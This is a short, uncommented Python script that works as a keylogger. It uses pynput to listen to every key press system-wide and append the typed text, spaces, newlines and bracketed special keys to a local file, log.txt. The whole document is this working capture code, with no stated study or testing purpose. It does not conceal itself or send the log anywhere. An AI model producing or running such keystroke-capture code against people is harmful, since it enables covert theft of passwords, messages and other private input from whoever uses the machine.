from pynput.keyboard import Listener

def writetofile(key):
    data = str(key).replace("'", "")

    if len(data) == 1:   # any single character (letter, number, symbol)
        pass

    elif data == "Key.space":
        data = " "

    elif data == "Key.enter":
        data = "\n"

    elif data in ["Key.shift", "Key.shift_r", "Key.shift_l",
                  "Key.ctrl", "Key.ctrl_l", "Key.ctrl_r",
                  "Key.alt", "Key.alt_l", "Key.alt_r"]:
        data = ""

    else:
        data = f"[{data.replace('Key.', '')}]"

    with open("log.txt", "a") as f:
        f.write(data)

with Listener(on_press=writetofile) as l:
    l.join()